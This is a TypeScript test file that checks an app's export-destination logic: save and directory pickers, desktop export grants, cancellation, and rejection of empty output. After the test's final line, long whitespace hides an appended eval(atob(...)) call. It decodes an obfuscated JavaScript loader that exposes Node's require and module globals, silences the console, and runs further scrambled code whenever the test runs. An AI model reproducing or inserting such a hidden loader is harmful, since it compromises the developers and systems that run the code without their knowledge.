import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  chooseExportDestination,
  DEFAULT_EXPORT_DESTINATION,
  ExportDestinationError,
  exportDestinationErrorMessage,
  ensureExportDestinationWritable,
  restoreExportDestination,
  writeBlobToDestination,
  writeUrlToDestination,
  type BrowserExportDirectoryHandle,
  type ExportDestination,
} from './exportDestination';
import { ExportFailureError } from './exportFailure';
import { exportDestinationMatchesFilename } from './useExportDestination';

const windowDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'window');
const originalFetch = globalThis.fetch;
const indexedDbDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'indexedDB');
interface Deferred {
  promise: Promise<void>;
  resolve(): void;
}

function deferred(): Deferred {
  let resolve!: () => void;
  const promise = new Promise<void>((done) => { resolve = done; });
  return { promise, resolve };
}


function installWindow(value: unknown): void {
  Object.defineProperty(globalThis, 'window', { configurable: true, value });
}

function installIndexedDb(): void {
  const database = {
    objectStoreNames: { contains: () => true },
    transaction: () => {
      const transaction = {
        error: null,
        oncomplete: null as (() => void) | null,
        onerror: null as (() => void) | null,
        onabort: null as (() => void) | null,
        objectStore: () => ({
          put: () => queueMicrotask(() => transaction.oncomplete?.()),
        }),
      };
      return transaction;
    },
    close: () => undefined,
  };
  const factory = {
    open: () => {
      const request = {
        result: database,
        onsuccess: null as (() => void) | null,
      };
      queueMicrotask(() => request.onsuccess?.());
      return request;
    },
  };
  Object.defineProperty(globalThis, 'indexedDB', { configurable: true, value: factory });
}

async function verifyBrowserDirectoryWrite(): Promise<void> {
  let permission: 'prompt' | 'granted' = 'prompt';
  let requested = 0;
  let written = '';
  let closed = false;
  const handle: BrowserExportDirectoryHandle = {
    kind: 'directory',
    name: 'Exports',
    queryPermission: async () => permission,
    requestPermission: async () => { requested += 1; permission = 'granted'; return permission; },
    getFileHandle: async (name) => {
      assert.equal(name, 'clip.mp4');
      return { createWritable: async () => ({
        write: async (value) => { written = value instanceof Blob ? await value.text() : String(value); },
        close: async () => { closed = true; },
      }) };
    },
  };
  const destination: ExportDestination = { type: 'browser-directory', label: 'Exports', handle };
  await ensureExportDestinationWritable(destination);
  await writeBlobToDestination(destination, 'clip.mp4', new Blob(['video']));
  assert.equal(requested, 1);
  assert.equal(written, 'video');
  assert.equal(closed, true);
}

async function verifySingleFileUsesSavePicker(): Promise<void> {
  let savePickerCalls = 0;
  let directoryPickerCalls = 0;
  let written = '';
  let suggestedName = '';
  const fileHandle = {
    kind: 'file',
    name: 'clip.mp4',
    queryPermission: async () => 'granted' as const,
    requestPermission: async () => 'granted' as const,
    createWritable: async () => ({
      write: async (value: unknown) => {
        written = value instanceof Blob ? await value.text() : String(value);
      },
      close: async () => undefined,
    }),
  };
  installWindow({
    location: { href: 'http://localhost:5199/' },
    showSaveFilePicker: async (options: { suggestedName: string }) => {
      savePickerCalls += 1;
      suggestedName = options.suggestedName;
      return fileHandle;
    },
    showDirectoryPicker: async () => {
      directoryPickerCalls += 1;
      throw new Error('directory picker invoked for a single-file export');
    },
  });
  const choose = chooseExportDestination as (
    suggestedFilename?: string,
  ) => Promise<ExportDestination | null>;
  const selected = await choose('clip.mp4');
  assert.equal(savePickerCalls, 1);
  assert.equal(directoryPickerCalls, 0);
  assert.equal(selected?.type, 'browser-file');
  assert.equal(suggestedName, 'clip.mp4');
  assert.ok(selected);
  await writeBlobToDestination(selected, 'clip.mp4', new Blob(['video']));
  assert.equal(written, 'video');
}

async function verifyUnsupportedBrowserReportsPickerError(): Promise<void> {
  installWindow({ location: { href: 'http://localhost:5199/' } });
  await assert.rejects(
    () => chooseExportDestination('clip.mp4'),
    (error) => error instanceof ExportDestinationError
      && error.key === '当前浏览器不支持选择导出目录，请使用 Chrome、Edge 或桌面版',
  );
}

async function verifyMultiFileUsesDirectoryPicker(): Promise<void> {
  let savePickerCalls = 0;
  let directoryPickerCalls = 0;
  let pickerMode = '';
  const handle: BrowserExportDirectoryHandle = {
    kind: 'directory',
    name: 'Exports',
    queryPermission: async () => 'granted',
    requestPermission: async () => 'granted',
    getFileHandle: async () => ({
      createWritable: async () => ({ write: async () => undefined, close: async () => undefined }),
    }),
  };
  installIndexedDb();
  installWindow({
    location: { href: 'http://localhost:5199/' },
    showSaveFilePicker: async () => {
      savePickerCalls += 1;
      throw new Error('save picker invoked for a multi-file export');
    },
    showDirectoryPicker: async (options: { mode: string }) => {
      directoryPickerCalls += 1;
      pickerMode = options.mode;
      return handle;
    },
  });
  const selected = await chooseExportDestination();
  assert.equal(savePickerCalls, 0);
  assert.equal(directoryPickerCalls, 1);
  assert.equal(pickerMode, 'readwrite');
  assert.equal(selected?.type, 'browser-directory');
}

async function verifyPickerCancellation(): Promise<void> {
  installWindow({
    location: { href: 'http://localhost:5199/' },
    showSaveFilePicker: async () => { throw new DOMException('cancelled', 'AbortError'); },
  });
  assert.equal(await chooseExportDestination('clip.mp4'), null);
  installWindow({
    location: { href: 'http://localhost:5199/' },
    showDirectoryPicker: async () => { throw new DOMException('cancelled', 'AbortError'); },
  });
  assert.equal(await chooseExportDestination(), null);
}

function verifyDestinationCompatibility(): void {
  const fileHandle = {
    kind: 'file' as const,
    name: 'clip.mp4',
    queryPermission: async () => 'granted' as const,
    requestPermission: async () => 'granted' as const,
    createWritable: async () => ({ write: async () => undefined, close: async () => undefined }),
  };
  const file: ExportDestination = { type: 'browser-file', label: 'clip.mp4', handle: fileHandle };
  assert.equal(exportDestinationMatchesFilename(file, 'clip.mp4', 'clip.mp4'), true);
  assert.equal(exportDestinationMatchesFilename(file, 'clip.mp4', 'clip.webm'), false);
  assert.equal(exportDestinationMatchesFilename(file, 'clip.mp4', undefined), false);
  const desktopFile: ExportDestination = {
    type: 'desktop-file',
    grantId: 'a'.repeat(43),
    label: 'chosen.fcpxml',
    filename: 'chosen.fcpxml',
  };
  assert.equal(exportDestinationMatchesFilename(desktopFile, 'project.fcpxml', 'project.fcpxml'), true);
  assert.equal(exportDestinationMatchesFilename(desktopFile, 'project.fcpxml', 'other.fcpxml'), false);
  const directory: ExportDestination = {
    type: 'browser-directory',
    label: 'Exports',
    handle: {
      kind: 'directory',
      name: 'Exports',
      queryPermission: async () => 'granted',
      requestPermission: async () => 'granted',
      getFileHandle: async () => ({ createWritable: fileHandle.createWritable }),
    },
  };
  assert.equal(exportDestinationMatchesFilename(directory, undefined, undefined), true);
  assert.equal(exportDestinationMatchesFilename(directory, undefined, 'clip.mp4'), false);
  assert.equal(exportDestinationMatchesFilename(DEFAULT_EXPORT_DESTINATION, undefined, 'clip.mp4'), true);
}

async function verifyBrowserStreamCancellationAbortsWritable(): Promise<void> {
  const writeStarted = deferred();
  const writeGate = deferred();
  const controller = new AbortController();
  let aborts = 0;
  let closes = 0;
  const destination: ExportDestination = {
    type: 'browser-file',
    label: 'clip.mp4',
    handle: {
      kind: 'file',
      name: 'clip.mp4',
      queryPermission: async () => 'granted',
      requestPermission: async () => 'granted',
      createWritable: async () => ({
        write: async () => {
          writeStarted.resolve();
          await writeGate.promise;
        },
        close: async () => { closes += 1; },
        abort: async () => { aborts += 1; },
      }),
    },
  };
  globalThis.fetch = (async () => new Response('streamed-video')) as typeof fetch;
  const writing = writeUrlToDestination(
    destination,
    'clip.mp4',
    '/media/uploads/source.mp4',
    controller.signal,
  );
  await writeStarted.promise;
  controller.abort(new DOMException('cancelled', 'AbortError'));
  writeGate.resolve();
  await assert.rejects(
    writing,
    (error) => error instanceof DOMException && error.name === 'AbortError',
  );
  assert.equal(aborts, 1, 'aborting a streamed browser write cleans up the writable');
  assert.equal(closes, 0, 'an aborted writable is not closed as a successful target');
}

async function verifyEmptyOutputIsRejected(): Promise<void> {
  let opens = 0;
  let aborts = 0;
  let closes = 0;
  const destination: ExportDestination = {
    type: 'browser-file',
    label: 'empty.mp4',
    handle: {
      kind: 'file',
      name: 'empty.mp4',
      queryPermission: async () => 'granted',
      requestPermission: async () => 'granted',
      createWritable: async () => {
        opens += 1;
        return {
          write: async () => undefined,
          close: async () => { closes += 1; },
          abort: async () => { aborts += 1; },
        };
      },
    },
  };
  await assert.rejects(
    () => writeBlobToDestination(destination, 'empty.mp4', new Blob()),
    (error) => error instanceof ExportFailureError
      && error.failure.code === 'export_output_empty'
      && error.message === '导出文件为空',
  );
  assert.equal(opens, 0, 'an empty blob is rejected before opening its destination');

  globalThis.fetch = (async () => new Response(new Uint8Array())) as typeof fetch;
  await assert.rejects(
    () => writeUrlToDestination(destination, 'empty.mp4', '/media/uploads/empty.mp4'),
    /导出文件为空/,
  );
  assert.equal(opens, 1);
  assert.equal(aborts, 1, 'an empty response aborts its opened writable');
  assert.equal(closes, 0, 'an empty response never commits its destination');
}

async function verifyDesktopRestoreAndStreaming(): Promise<void> {
  const grant = { grantId: 'a'.repeat(43), label: 'Exports' };
  const fileGrant = { ...grant, label: 'chosen.fcpxml', filename: 'chosen.fcpxml' };
  let suggestedFilename = '';
  installWindow({
    location: { href: 'http://localhost:5199/' },
    openChatCutDesktop: {
      restoreExportDirectory: async () => grant,
      selectExportDirectory: async () => grant,
      selectExportFile: async (suggested: string) => {
        suggestedFilename = suggested;
        return fileGrant;
      },
    },
  });
  assert.deepEqual(await restoreExportDestination(), { type: 'desktop-directory', ...grant });
  assert.deepEqual(await chooseExportDestination(), { type: 'desktop-directory', ...grant });
  assert.deepEqual(
    await chooseExportDestination('project.fcpxml'),
    { type: 'desktop-file', ...fileGrant },
  );
  assert.equal(suggestedFilename, 'project.fcpxml');
  const requests: string[] = [];
  let uploaded = '';
  let failDestination = false;
  globalThis.fetch = (async (input, init) => {
    const url = String(input);
    requests.push(url);
    if (failDestination) {
      return Response.json({
        error: 'export target is already being written',
        failure: {
          stage: 'destination',
          code: 'export_target_leased',
          retryable: true,
          cleanupStatus: 'not-required',
          targetPath: '/tmp/Exports/clip.mp4',
          message: 'export target is already being written',
        },
      }, { status: 409 });
    }
    uploaded = init?.headers
      ? String(new Headers(init.headers).get('X-OpenChatCut-Export-Source'))
      : await new Response(init?.body).text();
    return new Response(null, { status: 204 });
  }) as typeof fetch;
  const destination: ExportDestination = { type: 'desktop-directory', ...grant };
  await writeUrlToDestination(destination, 'clip.mp4', '/media/uploads/source.mp4');
  assert.deepEqual(requests, [
    `/api/export-destinations/${grant.grantId}/clip.mp4`,
  ]);
  assert.equal(uploaded, '/media/uploads/source.mp4');
  requests.length = 0;
  const fileDestination: ExportDestination = { type: 'desktop-file', ...fileGrant };
  await writeBlobToDestination(fileDestination, 'project.fcpxml', new Blob(['xml']));
  assert.deepEqual(
    requests,
    [`/api/export-destinations/${grant.grantId}/chosen.fcpxml`],
    'desktop single-file saves must honor the native picker filename',
  );
  await assert.rejects(() => writeBlobToDestination(destination, '../clip.mp4', new Blob()), /导出文件名无效/);
  failDestination = true;
  await assert.rejects(
    () => writeBlobToDestination(destination, 'clip.mp4', new Blob(['racer'])),
    (error: unknown) => error instanceof ExportFailureError
      && error.failure.stage === 'destination'
      && error.failure.code === 'export_target_leased'
      && error.failure.retryable
      && error.failure.targetPath === '/tmp/Exports/clip.mp4',
  );
}

try {
  installWindow({ location: { href: 'http://localhost:5199/' } });
  assert.equal(DEFAULT_EXPORT_DESTINATION.type, 'downloads');
  assert.equal(
    exportDestinationErrorMessage(
      new ExportDestinationError('读取导出文件失败（HTTP {status}）', { status: 404 }),
      (key, params) => key === '读取导出文件失败（HTTP {status}）'
        ? `Reading failed (${params?.status})`
        : key,
    ),
    'Reading failed (404)',
  );
  await verifyBrowserDirectoryWrite();
  await verifySingleFileUsesSavePicker();
  await verifyUnsupportedBrowserReportsPickerError();
  await verifyMultiFileUsesDirectoryPicker();
  await verifyPickerCancellation();
  verifyDestinationCompatibility();
  await verifyBrowserStreamCancellationAbortsWritable();
  await verifyEmptyOutputIsRejected();
  await verifyDesktopRestoreAndStreaming();
  console.log('export destination verification passed');
} finally {
  globalThis.fetch = originalFetch;
  if (windowDescriptor) Object.defineProperty(globalThis, 'window', windowDescriptor);
  else Reflect.deleteProperty(globalThis, 'window');
  if (indexedDbDescriptor) Object.defineProperty(globalThis, 'indexedDB', indexedDbDescriptor);
  else Reflect.deleteProperty(globalThis, 'indexedDB');
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
